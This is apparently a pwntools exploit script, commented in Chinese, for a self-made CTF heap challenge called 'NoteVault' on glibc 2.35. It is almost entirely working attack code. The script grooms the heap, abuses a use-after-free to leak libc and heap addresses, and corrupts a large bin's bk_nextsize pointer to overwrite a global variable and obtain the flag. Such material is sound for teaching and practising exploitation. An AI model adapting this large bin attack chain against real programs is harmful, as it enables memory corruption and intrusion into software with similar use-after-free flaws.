#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp.py —— 2B 自建 CTF 题 NoteVault 的 pwntools 利用脚本（glibc 2.35 / Ubuntu 22.04）

利用链：
  1. 堆布局：p1(0x430) + guard(0x20) + p2(0x420) + guard(0x20)
  2. free(p1)，再用 malloc(0x438) 把 p1 整理进 large bin(64)
  3. free(p2)，p2 留在 unsorted bin 中
  4. 利用 UAF show(0) 泄露 p1->fd（large bin head，libc 地址）
     与 p1->fd_nextsize（p1 自身 chunk 地址，heap 地址）
  5. 利用 UAF edit(0) 篡改 p1->bk_nextsize = &vip_score - 0x20，
     同时把 fd/bk/fd_nextsize 原样写回，避免破坏 large bin 链表
  6. malloc(0x438) 触发 unsorted bin 整理：p2(0x420) 比 large bin 中最小的
     p1(0x430) 还小，走 "smallest" 分支（glibc 2.35 该分支没有完整性检查），
     执行 victim->bk_nextsize->fd_nextsize = victim，
     等价于 *(vip_score) = p2 的 chunk 地址（一个很大的堆地址）
  7. 程序每次操作后检查 vip_score >= 0x10000，于是通过 VIP 校验并打印 flag

运行：python3 exp.py            # 默认启动本地 challenge 进程
      python3 exp.py --gdb      # 需要时用 gdb 附加（可选）
"""

import os
import re
import sys

from pwn import *
from pwn import ELF, context, log, p64, process, u64

context.log_level = "info"
context.arch = "amd64"
context.os = "linux"

HERE = os.path.dirname(os.path.abspath(__file__))
CHAL_DIR = os.path.normpath(os.path.join(HERE, "..", "challenge"))
CHAL = os.path.join(CHAL_DIR, "challenge")
FLAG_PATH = os.path.join(CHAL_DIR, "flag.txt")

# ---------- 关键地址 ----------
elf = ELF(CHAL, checksec=False)
VIP_SCORE = elf.sym["vip_score"]
if VIP_SCORE is None:
    log.failure("在 ELF 中找不到 vip_score 符号")
    sys.exit(1)

log.info(f"challenge      = {CHAL}")
log.info(f"&vip_score     = {hex(VIP_SCORE)}  (.bss, -no-pie 固定地址)")
log.info(f"VIP_THRESHOLD  = 0x10000")

# ---------- 启动进程 ----------
if "--gdb" in sys.argv:
    p = process(CHAL, cwd=CHAL_DIR)
    gdb.attach(p, gdbscript="set pagination off\nb check_vip\nc\n")
else:
    p = process(CHAL, cwd=CHAL_DIR)

# --record-input FILE：把发送给进程的全部字节记录下来，
# 供 gdb 以 `run < FILE` 的方式重放（用于生成 run_gdb_challenge.log 证据）
RECORD_PATH = None
if "--record-input" in sys.argv:
    RECORD_PATH = sys.argv[sys.argv.index("--record-input") + 1]
    _sent = bytearray()
    _orig_send = p.send

    def _record_send(data):
        _sent.extend(data)
        return _orig_send(data)

    p.send = _record_send


# ---------- 菜单封装 ----------
def cmd(choice):
    p.sendlineafter(b"> ", str(choice).encode())


def add(idx, size, content=b""):
    cmd(1)
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(size).encode())
    p.sendlineafter(b"content len: ", str(len(content)).encode())
    p.sendafter(b"content: ", content)


def edit(idx, content):
    cmd(2)
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"new content len: ", str(len(content)).encode())
    p.sendafter(b"new content: ", content)


def delete(idx):
    cmd(3)
    p.sendlineafter(b"index: ", str(idx).encode())


def show(idx):
    """show 会打印 size 字节的十六进制 dump；返回 (size, 原始字节)"""
    cmd(4)
    p.sendlineafter(b"index: ", str(idx).encode())
    p.recvuntil(b"size=")
    size = int(p.recvline().strip())
    data = p.recvuntil(b"========= NoteVault")  # dump 到下一个菜单头为止
    blob = {}
    for line in data.decode(errors="replace").splitlines():
        m = re.match(r"^([0-9a-f]+): ((?:[0-9a-f]{2} )+)", line)
        if m:
            blob[int(m.group(1), 16)] = bytes.fromhex(m.group(2))
    raw = b"".join(blob[k] for k in sorted(blob))
    return size, raw


def get_vip_score():
    cmd(5)
    p.recvuntil(b"vip_score = ")
    line = p.recvline().decode()
    return int(line.split()[0])


# ---------- 0. 攻击前：确认 vip_score 为 0 ----------
score0 = get_vip_score()
log.info(f"[0] 攻击前 vip_score = {score0}")
assert score0 == 0, "vip_score 初始值应为 0"

# ---------- 1. 堆布局 ----------
log.info("[1] 构造堆布局：p1(0x430) | guard | p2(0x420) | guard")
add(0, 0x428, b"A" * 8)      # p1: chunk 0x430
add(1, 0x18, b"B" * 8)       # guard1: 防止 free(p1) 时与相邻 chunk 合并
add(2, 0x418, b"C" * 8)      # p2: chunk 0x420，比 p1 小、同一个 large bin(64)
add(3, 0x18, b"D" * 8)       # guard2: 防止 free(p2) 时与 top chunk 合并

# ---------- 2. p1 进 large bin ----------
log.info("[2] free(p1) 后 malloc(0x438)，把 p1 整理进 large bin(64)")
delete(0)                    # p1 -> unsorted bin
add(4, 0x438, b"E" * 8)      # g3：请求 0x440，把 p1 挤进 large bin

# ---------- 3. p2 留 unsorted bin ----------
log.info("[3] free(p2)，p2 进入 unsorted bin，等待下一次整理")
delete(2)

# ---------- 4. UAF 泄露 libc / heap ----------
size, leak = show(0)         # p1 仍在 large bin 中，且 note[0].ptr 未清空
fd = u64(leak[0:8])          # p1->fd   -> large bin head（libc 地址）
bk = u64(leak[8:16])         # p1->bk   -> large bin head（libc 地址）
fd_nextsize = u64(leak[16:24])   # p1->fd_nextsize -> p1 自身 chunk 地址
bk_nextsize = u64(leak[24:32])   # p1->bk_nextsize -> p1 自身 chunk 地址
log.info(f"[4] UAF show(0) 泄露（note size = {size}）:")
log.info(f"    p1->fd          = {hex(fd)}")
log.info(f"    p1->bk          = {hex(bk)}")
log.info(f"    p1->fd_nextsize = {hex(fd_nextsize)}")
log.info(f"    p1->bk_nextsize = {hex(bk_nextsize)}")

assert fd == bk and fd > 0x100000000000, "未能泄露到 libc 地址"
assert fd_nextsize == bk_nextsize, "p1 的 nextsize 指针应指向自身 chunk"
heap_chunk = fd_nextsize
log.success(f"libc leak = {hex(fd)} (large bin head)")
log.success(f"heap leak = {hex(heap_chunk)} (p1 chunk)")

# ---------- 5. UAF 篡改 p1->bk_nextsize ----------
# chunk 偏移：fd=0x10, bk=0x18, fd_nextsize=0x20, bk_nextsize=0x28
# 用户数据偏移：p1[3] = bk_nextsize；fd/bk/fd_nextsize 原样写回
target_field = VIP_SCORE - 0x20
payload = p64(fd) + p64(bk) + p64(fd_nextsize) + p64(target_field)
log.info(f"[5] UAF edit(0)：p1->bk_nextsize = &vip_score - 0x20 = {hex(target_field)}")
edit(0, payload)

# ---------- 6. 触发 large bin attack ----------
log.info("[6] malloc(0x438) 触发 unsorted bin 整理：p2(0x420) 插入 large bin(64)")
log.info("    0x420 < 0x430 -> glibc 2.35 的 \"smallest\" 分支不做 bk_nextsize 检查")
log.info(f"    执行 victim->bk_nextsize->fd_nextsize = victim，即 *(vip_score) = p2 chunk")
add(5, 0x438, b"F" * 8)

# ---------- 7. 收 flag ----------
p.recvuntil(b"VIP check passed! ")
win_line = p.recvline().strip().decode()
log.success(f"[7] 程序输出: VIP check passed! {win_line}")
m = re.search(r"vip_score = (\d+)", win_line)
assert m, "未能从 win 信息中解析 vip_score"
vip_val = int(m.group(1))
expected_vip = heap_chunk + 0x450  # p2 chunk = p1 chunk + 0x430 + 0x20(guard)
assert vip_val == expected_vip, f"vip_score({hex(vip_val)}) != p2 chunk({hex(expected_vip)})"
log.success(f"    vip_score 被覆盖为 {hex(vip_val)}，等于 p2 chunk 地址 {hex(expected_vip)}")

p.recvuntil(b"flag: ")
flag = p.recvline().strip().decode()
log.success(f"[8] 收到 flag: {flag}")

# 读取文件内容做交叉验证（不依赖程序输出）
with open(FLAG_PATH, "r", encoding="utf-8") as f:
    expected = f.read().strip()
if flag == expected:
    log.success("flag 与 flag.txt 内容一致，利用成功")
else:
    log.warning(f"flag 与 flag.txt 不一致: {flag!r} vs {expected!r}")

p.close()

if RECORD_PATH:
    with open(RECORD_PATH, "wb") as f:
        f.write(bytes(_sent))
    log.info(f"已把本次发送的输入记录到 {RECORD_PATH}（供 gdb 重放）")

print(f"\n[RESULT] flag = {flag}")
